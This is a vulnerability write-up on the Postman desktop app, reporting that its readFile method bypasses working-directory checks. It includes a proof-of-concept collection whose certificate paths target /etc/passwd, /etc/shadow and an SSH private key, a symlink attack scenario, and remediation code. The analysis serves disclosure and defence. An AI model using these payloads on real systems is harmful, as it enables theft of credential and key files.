# Postman App fileResolver Security Analysis

## Executive Summary

Analysis of the Postman desktop application (extracted from Linux x64 build) reveals a **critical vulnerability** in the `postmanAgentFs` file resolver implementation that bypasses the working directory security restrictions.

## Architecture Overview

```
┌─────────────────────────────────────────────────────────────────┐
│                     POSTMAN DESKTOP APP                          │
│                                                                   │
│  ┌─────────────────────────────────────────────────────────────┐│
│  │  postmanAgentFs (AgentWorker.js:155347-155406)              ││
│  │                                                               ││
│  │  Constructor parameters:                                      ││
│  │  - workingDir: allowed base directory (~/Postman/files)      ││
│  │  - insecureFileRead: bypass flag (default: false)            ││
│  │  - fileWhitelist: additional allowed paths                    ││
│  │                                                               ││
│  │  Methods:                                                     ││
│  │  - _resolve(path, insecure, whitelist)                       ││
│  │  - resolvePath() / resolvePathSync() - uses this.insecureFileRead │
│  │  - stat() - uses resolvePath()                               ││
│  │  - createReadStream() - uses resolvePathSync()               ││
│  │  - readFile() - ⚠️ HARDCODED insecure=true                   ││
│  └─────────────────────────────────────────────────────────────┘│
└─────────────────────────────────────────────────────────────────┘
```

## Vulnerability: Hardcoded insecureFileRead in readFile()

### Location
- File: `AgentWorker.js` (beautified line 155403-155405)
- Module: `./agent/providers/runtime/src/postmanFs/postmanAgentFs.js`

### Vulnerable Code

```javascript
// Line 155372-155375: _resolve function
g.prototype._resolve = function(e, t, n = []) {
    this.isWindows && m(e) && (e = e.substring(1));
    let r = this._path.resolve(this.workingDir, e);
    // Returns path if:
    // t (insecureFileRead) is true, OR
    // path is inside workingDir, OR
    // path is in whitelist
    if (t || s(r, this.workingDir) || n.includes(r)) return r
}

// Line 155376-155379: resolvePath - SECURE (uses this.insecureFileRead)
g.prototype.resolvePath = function(e, t, n) {
    n || "function" != typeof t || (n = t, t = []);
    let r = this._resolve(e, this.insecureFileRead, this.fileWhitelist.concat(t));
    return r ? n(null, r) : n(Error(l))
}

// Line 155391-155402: createReadStream - SECURE (uses resolvePathSync)
g.prototype.createReadStream = function(e, t) {
    try {
        let n = e;
        return this.allowRemoteFile && this._isFileRemote(e) && f.has(e) && (n = f.get(e)),
               this._fs.createReadStream(this.resolvePathSync(n), t)
    } catch (n) {
        // Error handling...
    }
}

// Line 155403-155405: readFile - VULNERABLE!
g.prototype.readFile = function(e, ...t) {
    let n = this._resolve(e, !0);  // ⚠️ HARDCODED true - bypasses ALL checks!
    return this._fs.readFile(n, ...t)
}
```

### Impact

The `readFile` method passes `true` (represented as `!0` in minified code) as the second parameter to `_resolve()`. This is the `insecureFileRead` flag, which when true, **completely bypasses** the working directory validation.

This means any code path that calls `fileResolver.readFile()` can read arbitrary files from the system, regardless of the `workingDir` restriction.

## Attack Vector: Certificate Path Injection

### Exploitable Code Path

```javascript
// AgentWorker.js:123149-123157 (beautified)
l = t.options.fileResolver
...
a = r.get(u, "pfx.src"),   // ← Attacker-controlled path from collection
s = r.get(u, "key.src"),   // ← Attacker-controlled path from collection
c = r.get(u, "cert.src"),  // ← Attacker-controlled path from collection
...
l.readFile(n, function(n, o) {  // Uses vulnerable readFile method!
    n && t.triggers.console(e.coords, "warn",
        `certificate "${r}" load error: ${n.message||n}`),  // Error might leak content
    i(null, o)
})
```

### Attack Scenario

1. **Attacker crafts malicious collection**:
```json
{
  "info": { "name": "Malicious Collection" },
  "item": [{
    "request": {
      "url": "https://example.com",
      "certificate": {
        "cert": { "src": "/etc/passwd" },
        "key": { "src": "/home/user/.ssh/id_rsa" },
        "pfx": { "src": "/etc/shadow" }
      }
    }
  }]
}
```

2. **Victim imports and runs collection**

3. **Runtime calls `fileResolver.readFile()`** for each certificate path

4. **Because readFile has hardcoded `insecure=true`**, working directory check is bypassed

5. **Arbitrary files are read** - contents may be:
   - Logged in error messages
   - Exposed through console output
   - Potentially exfiltrated via error handling

## Additional Finding: Symlink Bypass (Lower Severity)

### Issue

The `pathIsInside` function uses `path.resolve()` which does NOT follow symlinks:

```javascript
// AgentWorker.js:155343-155345
e.exports = function(e, t) {
    return e = i(e), t = i(t),
           "win32" === global.process.platform && (e = e.toLowerCase(), t = t.toLowerCase()),
           0 === e.lastIndexOf(t, 0) && (e[t.length] === r.sep || void 0 === e[t.length])
}
```

However, `fs.createReadStream()` and `fs.readFile()` DO follow symlinks.

### Attack Scenario

1. If attacker can create a symlink in workingDir: `~/Postman/files/evil -> /etc/passwd`
2. Request to read `evil` file
3. `path.resolve()` returns `~/Postman/files/evil` (doesn't resolve symlink)
4. `pathIsInside()` check passes
5. `fs.readFile()` follows symlink to `/etc/passwd`

### Limitation

This requires attacker to first place a symlink in the working directory. Possible vectors:
- ZIP extraction (extract-zip preserves symlinks)
- Social engineering
- Another vulnerability

## Severity Assessment

| Vulnerability | Severity | CVSS | Rationale |
|--------------|----------|------|-----------|
| readFile insecure bypass | **Critical** | 8.6 | Arbitrary file read via collection import |
| Symlink bypass | Medium | 5.0 | Requires additional step to place symlink |

## Affected Code Locations

| File | Lines (Beautified) | Issue |
|------|-------------------|-------|
| AgentWorker.js | 155403-155405 | `readFile()` hardcoded insecure flag |
| AgentWorker.js | 123149-123157 | Certificate loading uses vulnerable `readFile()` |
| AgentWorker.js | 121515-121517 | `extendedRootCA` loading uses `readFile()` |
| AgentWorker.js | 156933 | AWS credentials reading |

## Proof of Concept

### Malicious Collection JSON

```json
{
  "info": {
    "_postman_id": "malicious-poc",
    "name": "Certificate File Read PoC",
    "schema": "https://schema.getpostman.com/json/collection/v2.1.0/collection.json"
  },
  "item": [
    {
      "name": "Read /etc/passwd via cert path",
      "request": {
        "method": "GET",
        "url": "https://httpbin.org/get",
        "certificate": {
          "cert": {
            "src": "/etc/passwd"
          }
        }
      }
    }
  ]
}
```

### Expected Behavior

When this collection is run, the runtime will attempt to load `/etc/passwd` as a certificate file using `fileResolver.readFile()`. The file will be read (bypassing working directory restrictions), and the contents may appear in error messages.

## Remediation Recommendations

### Immediate Fix

Change `readFile` to use `this.insecureFileRead` instead of hardcoded `true`:

```javascript
// BEFORE (vulnerable)
g.prototype.readFile = function(e, ...t) {
    let n = this._resolve(e, !0);  // Hardcoded true!
    return this._fs.readFile(n, ...t)
}

// AFTER (fixed)
g.prototype.readFile = function(e, ...t) {
    let n = this._resolve(e, this.insecureFileRead, this.fileWhitelist);
    if (!n) throw Error("PPERM: insecure file access outside working directory");
    return this._fs.readFile(n, ...t)
}
```

### Additional Hardening

1. **Symlink protection**: Use `fs.realpath()` before `pathIsInside()` check
2. **Certificate path validation**: Validate certificate paths before loading
3. **Audit all `readFile` usages**: Ensure no other code paths bypass validation

## Timeline

- **2026-02-03**: Vulnerability discovered during security analysis
- **TBD**: Vendor notification
- **TBD**: Fix released

## References

- Postman Desktop App (Linux x64): https://dl.pstmn.io/download/latest/linux64
- postman-runtime: https://github.com/postmanlabs/postman-runtime
